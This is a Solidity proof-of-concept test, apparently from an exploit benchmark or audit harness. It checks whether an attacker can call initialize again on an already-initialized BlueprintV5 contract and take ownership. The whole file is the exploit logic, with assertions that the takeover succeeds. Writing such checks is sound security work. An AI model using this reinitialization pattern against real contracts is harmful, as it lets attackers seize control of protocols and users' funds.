// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9009_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(address(0xBEEF));
        _protocol(address(blueprint));

        // Confirm the deployed contract is already initialized (owner set in setUp)
        address ownerBefore = blueprint.owner();
        assertTrue(ownerBefore != address(0), "owner already zero");

        // Attempt to reinitialize the already-initialized contract as attacker.
        // reinitializer(5) should revert because _initialized == 5.
        vm.prank(attacker);
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "reinitialize did not succeed - vulnerability not present");
        assertEq(blueprint.owner(), attacker, "owner not attacker");
    }
}
